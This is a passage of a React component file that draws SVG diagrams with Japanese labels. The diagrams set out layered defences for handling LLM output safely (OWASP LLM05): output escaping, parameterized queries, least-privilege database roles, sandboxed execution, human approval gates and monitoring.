        <text x="338" y="111" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
          AIチャット専用Markdownレンダラの機能制限
        </text>
        <text x="800" y="110" textAnchor="end" fill="#6ee7b7" fontSize="9.5">
          生成AI固有の対策
        </text>
        <text x="338" y="130" fill="#d4d4d8" fontSize="10">
          AI返答では外部画像埋め込み・HTML解釈を初期設定で無効化
        </text>

        <line x1="134" y1="134" x2="134" y2="154" stroke="#71717a" strokeWidth="1.2" strokeDasharray="3 3" markerEnd="url(#l5mac2-n)" />
        <line x1="569" y1="146" x2="569" y2="154" stroke="#71717a" strokeWidth="1.2" strokeDasharray="3 3" markerEnd="url(#l5mac2-n)" />

        <rect x="6" y="158" width="808" height="42" rx="8" fill="#18181b" stroke="#52525b" strokeWidth="1" />
        <text x="20" y="177" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
          CSP違反レポートと不審な外部通信ログの監視
        </text>
        <text x="800" y="176" textAnchor="end" fill="#a1a1aa" fontSize="9.5">
          一般的なセキュリティ対策
        </text>
        <text x="20" y="193" fill="#d4d4d8" fontSize="10">
          チャット画面から未承認ドメインへの通信試行が起きた際に監視ログへ集約して早期検知する（CloudWatch Logs）
        </text>
      </svg>
    );
  }

  if (kind === "db-least-priv-macro") {
    return (
      <svg
        viewBox="0 0 820 206"
        className="w-full h-auto"
        role="img"
        aria-label="DB専用ロールの最小権限、構造化出力スキーマ限定、クエリ監査ログを組み合わせる全体図"
      >
        <defs>
          <marker id="l5mac3-n" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="5.5" markerHeight="5.5" orient="auto-start-reverse">
            <path d="M 0 1 L 10 5 L 0 9 z" fill="#71717a" />
          </marker>
        </defs>

        <text x="6" y="15" fill="#a1a1aa" fontSize="11">
          パラメータ化クエリに加え、DB側アカウントの最小権限・構造化出力限定・クエリ監査を重ねる
        </text>

        <rect x="6" y="34" width="256" height="98" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
        <text x="20" y="57" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
          アプリケーション（STEP 2）
        </text>
        <text x="20" y="78" fill="#d4d4d8" fontSize="10">
          ・AI生成の生SQL実行を禁止
        </text>
        <text x="20" y="96" fill="#d4d4d8" fontSize="10">
          ・固定パラメータ化クエリへバインド
        </text>
        <text x="20" y="115" fill="#a1a1aa" fontSize="9.5">
          命令とデータを構造的に分離
        </text>

        <line x1="266" y1="64" x2="318" y2="54" stroke="#71717a" strokeWidth="1.4" markerEnd="url(#l5mac3-n)" />
        <line x1="266" y1="102" x2="318" y2="116" stroke="#71717a" strokeWidth="1.4" markerEnd="url(#l5mac3-n)" />

        <rect x="324" y="28" width="490" height="54" rx="8" fill="#18181b" stroke="#52525b" strokeWidth="1" />
        <text x="338" y="49" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
          AI検索専用DBロールの最小権限とRLS
        </text>
        <text x="800" y="48" textAnchor="end" fill="#a1a1aa" fontSize="9.5">
          一般的なセキュリティ対策
        </text>
        <text x="338" y="68" fill="#d4d4d8" fontSize="10">
          許可テーブルのSELECT専用に限定し他表参照・削除を禁止（Aurora / RDS）
        </text>

        <rect x="324" y="90" width="490" height="54" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
        <text x="338" y="111" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
          構造化出力スキーマによる検索条件限定
        </text>
        <text x="800" y="110" textAnchor="end" fill="#6ee7b7" fontSize="9.5">
          生成AI固有の対策
        </text>
        <text x="338" y="130" fill="#d4d4d8" fontSize="10">
          SQL文字列ではなく許可済みのJSON検索条件だけをAIに返させる
        </text>

        <line x1="134" y1="134" x2="134" y2="154" stroke="#71717a" strokeWidth="1.2" strokeDasharray="3 3" markerEnd="url(#l5mac3-n)" />
        <line x1="569" y1="146" x2="569" y2="154" stroke="#71717a" strokeWidth="1.2" strokeDasharray="3 3" markerEnd="url(#l5mac3-n)" />

        <rect x="6" y="158" width="808" height="42" rx="8" fill="#18181b" stroke="#52525b" strokeWidth="1" />
        <text x="20" y="177" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
          異常SQL検知とDB権限拒否の監査ログ監視
        </text>
        <text x="800" y="176" textAnchor="end" fill="#a1a1aa" fontSize="9.5">
          一般的なセキュリティ対策
        </text>
        <text x="20" y="193" fill="#d4d4d8" fontSize="10">
          SQLインジェクション試行やDB権限エラーを集約監視し、攻撃を即座に把握する（RDS監査ログ / CloudWatch）
        </text>
      </svg>
    );
  }

  if (kind === "os-sandbox-macro") {
    return (
      <svg
        viewBox="0 0 820 206"
        className="w-full h-auto"
        role="img"
        aria-label="使い捨て隔離サンドボックス、OS権限最小化、重要操作の人間承認ゲートを組み合わせる全体図"
      >
        <defs>
          <marker id="l5mac4-n" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="5.5" markerHeight="5.5" orient="auto-start-reverse">
            <path d="M 0 1 L 10 5 L 0 9 z" fill="#71717a" />
          </marker>
        </defs>

        <text x="6" y="15" fill="#a1a1aa" fontSize="11">
          シェル廃止・専用API化に加え、隔離サンドボックス・OS最小権限・人間承認ゲートを重ねる
        </text>

        <rect x="6" y="34" width="256" height="98" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
        <text x="20" y="57" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
          アプリケーション（STEP 2）
        </text>
        <text x="20" y="78" fill="#d4d4d8" fontSize="10">
          ・sh -c によるシェル実行を廃止
        </text>
        <text x="20" y="96" fill="#d4d4d8" fontSize="10">
          ・許可ファイル名のみ専用API呼出
        </text>
        <text x="20" y="115" fill="#a1a1aa" fontSize="9.5">
          連結コマンドの実行を構造的に遮断
        </text>

        <line x1="266" y1="64" x2="318" y2="54" stroke="#71717a" strokeWidth="1.4" markerEnd="url(#l5mac4-n)" />
        <line x1="266" y1="102" x2="318" y2="116" stroke="#71717a" strokeWidth="1.4" markerEnd="url(#l5mac4-n)" />

        <rect x="324" y="28" width="490" height="54" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
        <text x="338" y="49" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
          使い捨ての隔離サンドボックス実行
        </text>
        <text x="800" y="48" textAnchor="end" fill="#6ee7b7" fontSize="9.5">
          生成AI固有の対策
        </text>
        <text x="338" y="68" fill="#d4d4d8" fontSize="10">
          生成コード実行が必要な場合は秘密を持たない隔離コンテナ限定（Fargate）
        </text>

        <rect x="324" y="90" width="490" height="54" rx="8" fill="#18181b" stroke="#52525b" strokeWidth="1" />
        <text x="338" y="111" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
          OS実行権限・ファイル参照の最小化
        </text>
        <text x="800" y="110" textAnchor="end" fill="#a1a1aa" fontSize="9.5">
          一般的なセキュリティ対策
        </text>
        <text x="338" y="130" fill="#d4d4d8" fontSize="10">
          非特権ユーザー＋読取専用FSで秘密ファイルへの到達を遮断（IAM）
        </text>

        <line x1="134" y1="134" x2="134" y2="154" stroke="#71717a" strokeWidth="1.2" strokeDasharray="3 3" markerEnd="url(#l5mac4-n)" />
        <line x1="569" y1="146" x2="569" y2="154" stroke="#71717a" strokeWidth="1.2" strokeDasharray="3 3" markerEnd="url(#l5mac4-n)" />

        <rect x="6" y="158" width="808" height="42" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
        <text x="20" y="177" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
          サーバー操作・変更前の人間承認ゲート
        </text>
        <text x="800" y="176" textAnchor="end" fill="#6ee7b7" fontSize="9.5">
          生成AI固有の対策
        </text>
        <text x="20" y="193" fill="#d4d4d8" fontSize="10">
          運用AIにはコマンド案の提示だけを行わせ、担当者の目視承認を経てから実行する（SSM Automation）
        </text>
      </svg>
    );
  }

  return (
    <svg
      viewBox="0 0 820 184"
      className="w-full h-auto"
      role="img"
      aria-label="攻撃＋通常記号の両面テスト、共通安全レンダラ、CSP・ブロック率監視の継続運用図"
    >
      <defs>
        <marker id="l5mac5-n" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="5.5" markerHeight="5.5" orient="auto-start-reverse">
          <path d="M 0 1 L 10 5 L 0 9 z" fill="#71717a" />
        </marker>
      </defs>

      <text x="6" y="15" fill="#a1a1aa" fontSize="11">
        出力先ごとの正しい無害化を保つ継続運用：両面テスト・共通コンポーネント・ブロック率監視
      </text>

      <rect x="6" y="34" width="252" height="86" rx="8" fill="#18181b" stroke="#52525b" strokeWidth="1" />
      <text x="20" y="57" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
        攻撃＋通常記号の両面テスト
      </text>
      <text x="20" y="75" fill="#a1a1aa" fontSize="9.5">
        一般的なセキュリティ対策
      </text>
      <text x="20" y="94" fill="#d4d4d8" fontSize="10">
        XSS/SQLi遮断と通常記号通過を確認
      </text>
      <text x="20" y="109" fill="#a1a1aa" fontSize="9.5">
        （CI/CDで変更ごとに自動実行）
      </text>

      <line x1="262" y1="77" x2="286" y2="77" stroke="#71717a" strokeWidth="1.4" markerEnd="url(#l5mac5-n)" />

      <rect x="292" y="34" width="246" height="86" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
      <text x="306" y="57" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
        安全な共通出力部品の標準化
      </text>
      <text x="306" y="75" fill="#6ee7b7" fontSize="9.5">
        生成AI固有の対策
      </text>
      <text x="306" y="94" fill="#d4d4d8" fontSize="10">
        全画面で安全なエスケープを共通化
      </text>
      <text x="306" y="109" fill="#a1a1aa" fontSize="9.5">
        （社内共通UI・検索アダプタ）
      </text>

      <line x1="542" y1="77" x2="566" y2="77" stroke="#71717a" strokeWidth="1.4" markerEnd="url(#l5mac5-n)" />

      <rect x="572" y="34" width="242" height="86" rx="8" fill="#18181b" stroke="#52525b" strokeWidth="1" />
      <text x="586" y="57" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
        CSP違反・ブロック率の監視
      </text>
      <text x="586" y="75" fill="#a1a1aa" fontSize="9.5">
        一般的なセキュリティ対策
      </text>
      <text x="586" y="94" fill="#d4d4d8" fontSize="10">
        攻撃試行と誤ブロックを素早く検知
      </text>
      <text x="586" y="109" fill="#a1a1aa" fontSize="9.5">
        （AWS例: CloudWatch Metrics）
      </text>

      <rect x="6" y="136" width="808" height="40" rx="8" fill="#18181b" />
      <text x="20" y="160" fill="#a1a1aa" fontSize="10">
        禁止文字で弾くのではなく出力先ごとの正しいエスケープとパラメータ化を使うことで、過検知ゼロと強固な防御を両立できます。
      </text>
    </svg>
  );
}

/**
 * Defense-IR Overview SVG: 4-Stage Safe Output Handling Lifecycle for LLM05.
 */
export function Llm05LifecycleSvg() {
  return (
    <svg
      viewBox="0 0 820 132"
      className="w-full h-auto"
      role="img"
      aria-label="LLM05における出力形式検証、出力先ごとの無害化変換、実行先での防御、結果監査の4段階ライフサイクル図"
    >
      <defs>
        <marker id="l5lc-g" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="5.5" markerHeight="5.5" orient="auto-start-reverse">
          <path d="M 0 1 L 10 5 L 0 9 z" fill="#34d399" />
        </marker>
      </defs>

      <rect x="6" y="18" width="184" height="96" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
      <text x="20" y="42" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
        01 出力形式の検証
      </text>
      <text x="20" y="64" fill="#d4d4d8" fontSize="10">
        HTML・外部画像・SQL・
      </text>
      <text x="20" y="80" fill="#d4d4d8" fontSize="10">
        シェル記号を事前検査
      </text>
      <text x="20" y="100" fill="#a1a1aa" fontSize="9.5">
        AI出力を信用しない
      </text>

      <line x1="194" y1="66" x2="212" y2="66" stroke="#34d399" strokeWidth="1.4" markerEnd="url(#l5lc-g)" />

      <rect x="218" y="18" width="184" height="96" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
      <text x="232" y="42" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
        02 出力先ごとの無害化
      </text>
      <text x="232" y="64" fill="#d4d4d8" fontSize="10">
        HTMLエスケープ・
      </text>
      <text x="232" y="80" fill="#d4d4d8" fontSize="10">
        外部画像除去・値抽出
      </text>
      <text x="232" y="100" fill="#a1a1aa" fontSize="9.5">
        文脈に応じた安全変換
      </text>

      <line x1="406" y1="66" x2="424" y2="66" stroke="#34d399" strokeWidth="1.4" markerEnd="url(#l5lc-g)" />

      <rect x="430" y="18" width="184" height="96" rx="8" fill="#18181b" stroke="#52525b" strokeWidth="1" />
      <text x="444" y="42" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
        03 実行先での防御
      </text>
      <text x="444" y="64" fill="#d4d4d8" fontSize="10">
        CSP・パラメータ化クエリ・
      </text>
      <text x="444" y="80" fill="#d4d4d8" fontSize="10">
        シェル不使用APIで実行
      </text>
      <text x="444" y="100" fill="#a1a1aa" fontSize="9.5">
        命令とデータを分離
      </text>

      <line x1="618" y1="66" x2="636" y2="66" stroke="#34d399" strokeWidth="1.4" markerEnd="url(#l5lc-g)" />

      <rect x="642" y="18" width="172" height="96" rx="8" fill="#18181b" stroke="#52525b" strokeWidth="1" />
      <text x="656" y="42" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
        04 実行結果の監査
      </text>
      <text x="656" y="64" fill="#d4d4d8" fontSize="10">
        XSS・外部送信・SQLi・
      </text>
      <text x="656" y="80" fill="#d4d4d8" fontSize="10">
        不正コマンドを継続監視
      </text>
      <text x="656" y="100" fill="#a1a1aa" fontSize="9.5">
        通常記号はアラート0件
      </text>
    </svg>
  );
}
